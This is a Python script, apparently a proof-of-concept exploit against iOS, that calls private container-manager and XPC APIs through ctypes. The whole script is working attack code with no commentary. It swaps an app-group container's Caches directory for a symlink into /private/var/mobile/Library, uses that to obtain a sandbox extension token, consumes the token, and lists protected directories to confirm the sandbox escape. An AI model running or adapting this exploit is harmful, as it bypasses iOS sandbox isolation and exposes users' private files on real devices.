import ctypes, os, sys

GROUPS = ["group.libterm", "group.libtermbin"]
TARGETS = [
    "/private/var/mobile/Library",
    "/private/var/mobile/Library/Caches",
    "/private/var/mobile/Library/Preferences",
]
FLAGS_LIST = [0x8100000000, 0xA300000000]

cm = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')
libc.sandbox_extension_consume.restype = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes = [ctypes.c_void_p]
xpc.xpc_array_create.restype = ctypes.c_void_p
xpc.xpc_array_create.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype = ctypes.c_void_p
xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_create.restype = ctypes.c_void_p
cm.container_query_get_single_result.restype = ctypes.c_void_p
cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
cm.container_object_get_path.restype = ctypes.c_char_p
cm.container_object_get_path.argtypes = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
cm.container_query_free.argtypes = [ctypes.c_void_p]
cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]

def q(grp, part, flags):
    qq = cm.container_query_create()
    if not qq: return None, None
    cm.container_query_set_class(qq, 7)
    arr = xpc.xpc_array_create(None, 0)
    xpc.xpc_array_append_value(arr, xpc.xpc_string_create(grp.encode()))
    cm.container_query_set_group_identifiers(qq, arr)
    cm.container_query_operation_set_part(qq, part)
    cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq); return None, None
    p = cm.container_object_get_path(obj)
    tp = cm.container_copy_sandbox_token(obj)
    tok = ctypes.string_at(tp).decode() if tp else None
    if tp: libc.free(tp)
    cm.container_query_free(qq)
    return (p.decode() if p else None), tok

def tokpath(tok):
    if not tok: return None
    for piece in tok.split(";"):
        if piece.startswith("/"): return piece
    return None

def try_target(grp, cont, target, flags):
    lib = cont + "/Library"
    caches = lib + "/Caches"
    bak = caches + ".splork_try"
    os.makedirs(lib, exist_ok=True)
    if os.path.islink(caches): os.unlink(caches)
    if os.path.exists(bak): os.rename(bak, bak + "." + str(os.getpid()))
    if not os.path.exists(caches): os.makedirs(caches)
    os.rename(caches, bak)
    os.symlink(target, caches)
    p, tok = q(grp, 3, flags)
    if os.path.islink(caches): os.unlink(caches)
    os.rename(bak, caches)
    tp = tokpath(tok)
    return p, tok, tp

print("=== BEFORE ===", flush=True)
for t in TARGETS:
    try:
        print("  listdir %s -> OK (%d)" % (t, len(os.listdir(t))), flush=True)
    except Exception as e:
        print("  listdir %s -> %s" % (t, e), flush=True)

win = False
for grp in GROUPS:
    cont, _ = q(grp, 0, 0x900000001)
    print("\n=== GROUP %s container=%s ===" % (grp, cont), flush=True)
    if not cont: continue
    for target in TARGETS:
        for flags in FLAGS_LIST:
            p, tok, tp = try_target(grp, cont, target, flags)
            ok = bool(tp and tp.startswith(target))
            print("  target=%s flags=0x%x -> tokpath=%s %s" % (
                target, flags, tp, "MATCH" if ok else ""), flush=True)
            if ok:
                win = True
                h = libc.sandbox_extension_consume(tok.encode() + b"\0")
                print("    handle:", h, flush=True)
                if h >= 0:
                    for probe in ["/private/var/mobile/Library",
                                  "/private/var/mobile/Library/Caches",
                                  "/private/var/mobile/Library/Preferences"]:
                        try:
                            ents = os.listdir(probe)
                            print("    listdir OK %s (%d): %s" % (
                                probe, len(ents), ents[:5]), flush=True)
                        except Exception as e:
                            print("    listdir ERR %s -> %s" % (probe, e), flush=True)
                    libc.sandbox_extension_release(h)
                    print("    released", flush=True)
                break
        if win: break
    if win: break

print("\n=== DONE win=%s ===" % win, flush=True)
